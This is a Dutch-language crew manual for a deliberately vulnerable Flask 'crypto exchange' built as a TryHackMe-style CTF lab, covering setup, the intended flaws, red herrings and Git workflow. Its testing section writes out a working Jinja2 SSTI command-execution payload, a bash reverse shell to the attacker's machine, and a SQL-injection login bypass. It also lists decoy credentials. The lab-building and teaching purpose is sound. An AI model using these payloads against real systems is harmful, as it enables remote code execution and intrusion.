# Void-Chain Portaal — Crew-handleiding

> [!WARNING]
> **⚠️ Bewust kwetsbaar. Alleen voor een geïsoleerde labomgeving. Niet gelieerd aan Binance.**
>
> Deze app is met opzet onveilig (file upload → RCE, SQL-injectie, zwakke hashes,
> debug-modus). Draai hem **alleen op de geïsoleerde oefen-VM**. Zet hem nooit op
> een echt netwerk, het schoolnetwerk of het open internet. Dus ook **geen tunnel**
> (cloudflared, ngrok e.d.) naar deze app: dan kan iedereen op internet een shell
> op je VM krijgen. Alle namen, wallets, sleutels en wachtwoorden hier zijn nep.

Interne handleiding voor de Void-Chain-crew. Dit is het **webapp-gedeelte** van
de Void-Chain TryHackMe-room: een nep-cryptobeurs die **bewust kwetsbaar** is.
Het is de voordeur van de room (vlag 1).

## Inhoud

1. [Wat het is](#1-wat-het-is)
2. [Vereisten](#2-vereisten)
3. [Eerste keer opzetten](#3-eerste-keer-opzetten) (+ [oude kopie bijwerken](#3b-al-een-oude-kopie-op-je-vm-repo-heette-eerst-binance-planet))
4. [De app draaien](#4-de-app-draaien)
5. [Mappenstructuur](#5-mappenstructuur)
6. [De bewuste kwetsbaarheden](#6-de-bewuste-kwetsbaarheden)
7. [Dwaalsporen (red herrings)](#7-dwaalsporen-red-herrings)
8. [Werken met Git en GitHub](#8-werken-met-git-en-github)
9. [Status / TODO](#9-status--todo)
10. [Resetten tussen runs](#10-resetten-tussen-runs)
11. [Problemen oplossen](#11-problemen-oplossen)

---

## 1. Wat het is

Een kleine Flask-website voor "Void-Chain", een next-gen cryptobeurs. Drie publieke pagina's:

| Pagina   | URL         | Wat het doet                                          |
|----------|-------------|-------------------------------------------------------|
| Home     | `/`         | Landingspagina van de beurs (markten, reserves, cijfers). |
| Careers  | `/careers`  | Vacaturepagina met een **CV-upload** — dit is de ingang. |
| Login    | `/login`    | Login voor het handelsaccount — kwetsbaar voor SQL-injectie. |

Daarnaast zijn er een paar **verborgen dwaalsporen** (zie [sectie 7](#7-dwaalsporen-red-herrings)).

Het doel van de aanvaller is de CV-upload misbruiken om een shell te krijgen
(vlag 1), daarna via de SQL-injectie op de login de gebruikersdatabase leegtrekken
(vlag 2), en ten slotte root worden en de wallet leegtrekken (vlag 3). **Alleen
vlag 1 en de login-injectie staan in deze repo** — zie [Status](#9-status--todo).

---

## 2. Vereisten

- Een Linux-VM (de room draait op Ubuntu Server).
- Python 3.10+ (de vaste versies in `requirements.txt` hebben minimaal 3.10 nodig).
- Het pakket `python3-venv` (Ubuntu: `sudo apt install python3-venv`).
- Git.
- Poort **80** vrij (de app bindt hem, dus `sudo` nodig).

---

## 3. Eerste keer opzetten

Op de VM:

```bash
git clone https://github.com/annyeongps4-bit/Void-Chain-planet.git
cd Void-Chain-planet/flask-login
python3 -m venv venv              # virtuele omgeving aanmaken
source venv/bin/activate          # activeren
pip install -r requirements.txt   # installeert Flask e.d. in exact de vaste versies
cp .env.example .env              # nep-wallet-sleutel (dwaalspoor) klaarzetten
```

**Wat is een venv?** Een aparte "doos" met Python-pakketten, alleen voor dit
project. Zo bijten de pakketten van verschillende projecten elkaar niet. De venv
staat **niet** in Git: iedereen maakt hem zelf aan met de commando's hierboven.

**Waarom vaste versies?** In `requirements.txt` staat bijvoorbeeld
`Flask==3.1.3` in plaats van alleen `Flask`. Zo draait elke VM precies dezelfde
versie, en gedragen de lekken zich overal hetzelfde. Een pakket bijwerken doe je
zo (en daarna commit je het via een pull request, zie [sectie 8](#8-werken-met-git-en-github)):

```bash
pip install -U Flask                # nieuwere versie installeren
pip freeze > requirements.txt       # de lijst met vaste versies opnieuw opslaan
```

> `pip freeze` haalt de commentaarregels bovenaan `requirements.txt` weg. Zet ze
> terug als je wilt, het werkt ook zonder.

De database (`void.db`) en de map `uploads/` worden automatisch aangemaakt bij de
eerste start — dat hoef je niet met de hand te doen.

### 3b. Al een oude kopie op je VM? (repo heette eerst `Binance-planet`)

Sinds 2 december 2026 zijn er drie dingen veranderd die je **één keer** moet
oplossen op een VM die de repo al had:

**1. De repo heet nu `Void-Chain-planet`.** De oude link stuurt GitHub nog
door, maar zet je kopie op de nieuwe naam:

```bash
cd ~/Binance-planet               # of waar je oude kopie staat
git remote set-url origin https://github.com/annyeongps4-bit/Void-Chain-planet.git
git pull
cd .. && mv Binance-planet Void-Chain-planet
```

Start je de app via een script of service met het oude pad erin? Pas dat pad ook aan.

**2. De venv staat niet meer in Git.** Daardoor heeft `git pull` je oude
`venv/` (half) weggehaald. Maak hem opnieuw:

```bash
cd ~/Void-Chain-planet/flask-login
rm -rf venv
python3 -m venv venv
./venv/bin/pip install -r requirements.txt
cp .env.example .env
```

**3. De hostname van de VM.** Heet je VM nog `binance` (check met `hostname`)?
Hernoem hem, zodat er nergens meer een echte merknaam in de room zit:

```bash
sudo hostnamectl set-hostname void-chain
sudo sed -i 's/\bbinance\b/void-chain/g' /etc/hosts
```

De tweede regel past ook `/etc/hosts` aan. Vergeet je die, dan klaagt `sudo`
met `unable to resolve host`.

---

## 4. De app draaien

```bash
sudo ./venv/bin/python app.py
```

- Bindt `0.0.0.0:80`, dus bereikbaar vanaf je Kali-machine op `http://<VM-IP>/`.
- `sudo` is nodig omdat poort 80 een geprivilegieerde poort is.
- `debug=True` staat **bewust aan** — het lekt stacktraces en SQL-fouten, die
  spelers als hint gebruiken. Laat dit aan staan.

Het IP van de VM vind je met `ip a`. Stop de app met `Ctrl+C`.

---

## 5. Mappenstructuur

```
Void-Chain-planet/
├── README.md                  # korte waarschuwing + link naar deze handleiding
└── flask-login/
    ├── README.md              # deze handleiding
    ├── .gitignore             # wat NOOIT in Git mag (venv, databases, uploads, .env)
    ├── .env.example           # nep-wallet-sleutel (dwaalspoor) → op de VM kopiëren naar .env
    ├── app.py                 # startpunt (maakt de app, draait op :80)
    ├── requirements.txt       # vaste versies van Flask en de rest
    ├── flag1.txt              # vlag 1
    ├── void.db                # SQLite-database (auto-aangemaakt, niet in Git)
    ├── uploads/               # geüploade CV's (auto-aangemaakt, niet in Git)
    └── portal/
        ├── __init__.py        # app-factory — registreert de pagina's, bouwt de DB
        ├── config.py          # bestandspaden (DB_PATH, UPLOAD_DIR)
        ├── db.py              # maakt + vult void.db (nep-users & wallets)
        ├── main.py            # homepage + de dwaalsporen (robots.txt, backups, /api/debug)
        ├── auth.py            # de /login-route  (hier zit de SQL-injectie)
        ├── careers.py         # de /careers-upload (file upload + SSTI → RCE)
        ├── templates/         # alleen HTML (Jinja2)
        │   ├── base.html      # gedeelde layout: navbalk + footer
        │   ├── home.html      # landingspagina
        │   ├── careers.html   # vacatures + uploadformulier
        │   ├── login.html     # loginformulier
        │   └── decoy.html     # nep-mapoverzicht voor /admin-backup/
        └── static/            # CSS en JS (gescheiden van de HTML)
            ├── css/style.css  # ALLE styling staat hier
            └── js/ticker.js   # nep "live" prijs-ticker op de homepage
```

**Uiterlijk aanpassen:** HTML staat in `templates/`, alle styling in
`static/css/style.css`. Zie je na een CSS-wijziging nog de oude stijl, doe dan een
harde refresh met **Ctrl+F5** (Flask cachet de bestanden in `/static/`).

---

## 6. De bewuste kwetsbaarheden

Dit zijn **features, geen bugs** — niet "repareren". Elk lek heeft in de code een
`KWETSBAAR (OWASP …)`-commentaar erboven. Laat die staan; ze leggen de bedoeling
uit en scheelt werk in het verslag.

| # | Lek | Bestand | OWASP Top 10 (2021) |
|---|-----|---------|---------------------|
| 1 | Unrestricted file upload (geen extensie-/typecheck) | `careers.py` | **A04** Insecure Design (CWE-434) |
| 2 | Bestandsnaam niet opgeschoond → path traversal | `careers.py` | **A01** Broken Access Control (CWE-22) |
| 3 | SSTI: geüpload bestand gaat door Jinja2 → RCE (vlag 1) | `careers.py` | **A03** Injection |
| 4 | SQL-injectie op het loginformulier | `auth.py` | **A03** Injection |
| 5 | Ongesalte MD5-wachtwoordhashes | `db.py` | **A02** Cryptographic Failures |
| 6 | `debug=True` + uitgebreide SQL-foutmeldingen | `app.py`, `auth.py` | **A05** Security Misconfiguration |

**Waarom staat de upload onder A04 en niet A01?** OWASP deelt zwakheden in via
CWE-nummers. "Unrestricted upload" is CWE-434, en die valt in de 2021-lijst onder
A04 Insecure Design. A01 klopt wél voor het path-traversal-deel (CWE-22).

**Let op bij lek 6:** met `debug=True` staat ook de Werkzeug-debugconsole
(`/console`) aan. Die is beveiligd met een PIN, maar het is wel een extra pad.

**Nieuwere OWASP-lijst.** Sinds november 2025 is er een OWASP Top 10 2025, met
andere nummers. Gebruikt je docent die versie, dan zet je ze zo om:

| 2021 | 2025 |
|------|------|
| A01 Broken Access Control | A01 Broken Access Control |
| A02 Cryptographic Failures | A04 Cryptographic Failures |
| A03 Injection | A05 Injection |
| A04 Insecure Design | A06 Insecure Design |
| A05 Security Misconfiguration | A02 Security Misconfiguration |

### Vlag 1 testen (het upload-pad)

Dit is de hoofdaanval en moet volledig werken vóór een checkpoint.

1. Zet op je Kali-machine een listener klaar:
   ```bash
   nc -lvnp 4444
   ```
2. Maak een webshell-bestand met de naam `cv.pdf.html` met een Jinja2-payload:
   ```
   {{ cycler.__init__.__globals__.os.popen(request.args.get('c')).read() }}
   ```
3. Upload het op `http://<VM-IP>/careers`.
4. Voer een commando uit vanuit de browser (de output verschijnt op de pagina):
   ```
   http://<VM-IP>/careers/uploads/cv.pdf.html?c=id
   ```
5. Upgrade naar een reverse shell (URL-encode de spaties/tekens):
   ```
   ?c=bash -c 'bash -i >& /dev/tcp/<KALI-IP>/4444 0>&1'
   ```
   Je listener vangt een shell als `www-data`.

> Het geüploade bestand gaat door Jinja2 **ongeacht de extensie**, dus de
> `.html`/`.pdf`-naam is puur voor de realiteit — elke naam werkt.

### De login-SQL-injectie testen

Op `/login`, in het gebruikersnaam-veld:
```
'or true--'

bij het wachtwoord kan je gwn iets invullen
```
De pagina toont elke gebruiker en diens MD5-hash. De hash van `dev`
(`21232f...1fc3`) is `md5("admin")` en kraakt direct met rockyou.

---

## 7. Dwaalsporen (red herrings)

Een **dwaalspoor** is iets dat er exploitbaar uitziet, maar doodloopt. Het leert
spelers hun vondsten te controleren en niet elk spoor blind te volgen. Ze zijn
bewust zo gebouwd dat ze aan elkaar haken: spoor 1 noemt bestandsnamen die je bij
spoor 2 terugvindt.

| # | Hoe vind je het | Wat zie je | Waarom loopt het dood | Wat het leert |
|---|-----------------|------------|-----------------------|---------------|
| 1 | `/robots.txt` → `Disallow: /admin-backup/` | Nep-mapoverzicht (`config.old`, `settings.bak`, `users_export.csv`) en in de broncode (Ctrl+U) `flag{bijna_maar_nee_blijf_zoeken}` | De bestanden zijn niet te openen. De flag telt niet: echte vlaggen hebben de vorm `VOID{…}` | Recon via `robots.txt`; een verbod is nog geen lek |
| 2 | Map-brute-force (gobuster/ffuf) vindt `/backup/` | `config.old` en `settings.bak` met `admin:Winter2024!` | Het echte admin-wachtwoord is anders, dus inloggen faalt | Niet elke gevonden inlog is de juiste |
| 3 | `/api/debug` (staat in standaard-wordlists) | JSON met `todo: testgebruiker root:toor verwijderen` | Gebruiker `root` bestaat niet in `void.db` | Debug-output kan misleiden |
| 4 | `.env` op de VM (na een shell) | Testnet-sleutel `0x000…000` | Lege testnet-wallet, sleutel is ongeldig | Eerst checken voordat je tijd in "buit" steekt |

Snel testen vanaf je Kali-machine:

```bash
curl http://<VM-IP>/robots.txt
curl http://<VM-IP>/backup/config.old
curl http://<VM-IP>/api/debug
```

> [!IMPORTANT]
> Zorg dat **geen echt account** op de VM `Winter2024!` of `root`/`toor` als
> wachtwoord heeft (ook niet het root-account van de VM zelf). Anders wordt een
> dwaalspoor ineens een echte ingang.

De code staat in `portal/main.py` (gemarkeerd met `DWAALSPOOR`) en
`portal/templates/decoy.html`. De nep-sleutel staat in `.env.example`.

---

## 8. Werken met Git en GitHub

### 8.1 Wat nooit in Git hoort (`.gitignore`)

Een `.gitignore` is een lijst met bestanden die Git overslaat. Bij ons:

| Wat | Waarom niet in Git |
|-----|--------------------|
| `venv/`, `__pycache__/`, `*.pyc` | Wordt op elke machine zelf gemaakt; hoort bij jouw computer, niet bij de code |
| `.env` | Hier horen sleutels in. Alleen `.env.example` (met de nep-sleutel) staat in Git |
| `void.db`, `tickets.db` | Worden bij elke start opnieuw gemaakt |
| `uploads/` | Daar landen geüploade webshells — die wil je nooit in je repo |
| `*.bak`, `cloudflared.deb` | Back-ups en grote installatiebestanden |

**Let op:** een `.gitignore` houdt alleen *nieuwe* bestanden tegen. Wat al eerder
gecommit was, blijft staan tot je het zelf weghaalt. Daarom zijn op 2 december
2026 `venv/`, `__pycache__/`, `tickets.db` en `cloudflared.deb` uit de repo
gehaald. In de oude commits (de geschiedenis) staan ze nog wel.

### 8.2 `main` is beschermd: werken via een pull request

Niemand kan meer rechtstreeks naar `main` pushen. Een wijziging gaat zo:
je maakt een eigen **branch** (een zijlijn van de code), en vraagt met een
**pull request** (PR) of die zijlijn in `main` mag. Zo overschrijft niemand per
ongeluk andermans werk.

**Via de GitHub-website:**

1. Open het bestand en klik op het potloodje om te bewerken.
2. Klik op **Commit changes…** en kies
   **Create a new branch for this commit and start a pull request**.
3. Geef de branch een naam (bijv. `jeff-login-fix`) → **Propose changes** →
   **Create pull request**.
4. Laat een crewlid even meekijken, en klik dan **Merge pull request**.

**Via de terminal:**

```bash
git switch main && git pull          # begin altijd vanaf de nieuwste main
git switch -c mijn-wijziging         # nieuwe branch maken
# ... bestanden aanpassen ...
git add .
git commit -m "Korte beschrijving van je wijziging"
git push -u origin mijn-wijziging    # branch naar GitHub sturen
```

Git print daarna een link. Open die → **Create pull request** → **Merge**.
Ruim daarna op met `git switch main && git pull`.

Op de **VM** push je nooit; daar doe je alleen `git pull` op `main`.

De regel (Settings → Rules → Rulesets → `main beschermen`) zegt:
pull request verplicht, geen force-push, en `main` kan niet verwijderd worden.
Er is **geen goedkeuring verplicht**, dus je kunt je eigen PR mergen. Wil je dat
altijd iemand anders eerst kijkt? Zet "Required approvals" in die regel op 1.

### 8.3 Secret scanning en push protection

GitHub scant de repo op per ongeluk gelekte sleutels (API-keys, wachtwoorden).
**Push protection** blokkeert een `git push` als er een echte sleutel in zit.

Word je geblokkeerd? Haal de sleutel uit het bestand, zet hem in `.env` (die staat
in `.gitignore`) en commit opnieuw. Klik **nooit** "allow secret" voor een echte
sleutel. De nep-sleutel van `0x000…000` herkent GitHub niet als echt; die mag dus
gewoon in `.env.example`.

### 8.4 Toegang en zichtbaarheid

- **Schrijfrechten:** eigenaar `annyeongps4-bit` en collaborator `jeffayro`.
  Komt er iemand bij? Settings → Collaborators → Add people.
- **Wiki, Issues en Projects staan uit** — we plannen in Trello.
- **De repo is openbaar.** Iedereen kan de code, de oplossingen in deze handleiding
  en `flag1.txt` lezen. Voor een CTF is dat een spoiler. Privé maken kan via
  Settings → General → Change visibility, maar let op: secret scanning is alleen
  gratis voor openbare repos, en branch protection werkt op een privé-repo alleen
  met GitHub Pro (gratis voor studenten via het GitHub Student Developer Pack).

---

## 9. Status / TODO

Gebouwd en werkend in deze repo:

- [x] Home-, Careers- en Login-pagina's (volledig herontwerp, HTML/CSS gescheiden)
- [x] Vlag 1 — file upload + SSTI → RCE
- [x] Login-SQL-injectie + zwakke MD5-hashes (voedt vlag 2)
- [x] `flag1.txt`
- [x] Dwaalsporen: `robots.txt` → `/admin-backup/`, `/backup/`, `/api/debug`
- [x] `.env.example` met nep-testnetsleutel (de dwaalspoor-`.env`-sleutel)
- [x] Vaste versies in `requirements.txt`, OWASP-labels bij elk lek
- [x] Repo hernoemd naar `Void-Chain-planet`, `main` beschermd, secret scanning aan

Nog niet in deze repo (op de VM te zetten, of nog te bouwen):

- [ ] `.env` op de VM zetten (`cp .env.example .env`)
- [ ] Hostname van de VM van `binance` naar `void-chain` ([sectie 3b](#3b-al-een-oude-kopie-op-je-vm-repo-heette-eerst-binance-planet))
- [ ] `flag2.txt` in `/home/dev/`
- [ ] Privilege escalation (`dev` → root via `sudo less`)
- [ ] `/root/wallet/` keystore, `drain.py` en `flag3.txt`
- [ ] Wallet-admin-service op poort 8080 *(beslis: bouwen of uit het ontwerpdoc halen)*

---

## 10. Resetten tussen runs

- **Geüploade webshells wissen:** `rm -rf uploads/*`
- **Database opnieuw opbouwen:** `rm void.db` (wordt bij de volgende start
  opnieuw gegenereerd vanuit `db.py`).
- **Nep-`.env` terugzetten:** `cp .env.example .env`

---

## 11. Problemen oplossen

| Symptoom                             | Oplossing                                                   |
|--------------------------------------|-------------------------------------------------------------|
| `Permission denied` bij starten      | Poort 80 heeft `sudo` nodig.                                 |
| `Address already in use`             | Er draait nog een oude instantie: `sudo pkill -f app.py`.   |
| `No module named flask`              | Activeer de venv / `pip install -r requirements.txt`.       |
| `./venv/bin/python: No such file` na een pull | De venv staat niet meer in Git: maak hem opnieuw ([3b](#3b-al-een-oude-kopie-op-je-vm-repo-heette-eerst-binance-planet)). |
| `ensurepip is not available`         | `sudo apt install python3-venv`, daarna opnieuw `python3 -m venv venv`. |
| `sudo: unable to resolve host`       | `/etc/hosts` heeft nog de oude hostname ([3b](#3b-al-een-oude-kopie-op-je-vm-repo-heette-eerst-binance-planet)). |
| `git push` geweigerd: "protected branch" / "must be made through a pull request" | `main` is beschermd: werk via een branch + pull request ([8.2](#82-main-is-beschermd-werken-via-een-pull-request)). |
| `git push` geblokkeerd: "secret detected" | Er zit een echte sleutel in je commit. Haal hem eruit en zet hem in `.env` ([8.3](#83-secret-scanning-en-push-protection)). |
| CSS-wijzigingen verschijnen niet     | Harde refresh (Ctrl+F5) — `/static/` wordt gecachet.        |
| Upload werkt maar geen shell terug   | Check je Kali-IP in de payload en of de listener draait.    |
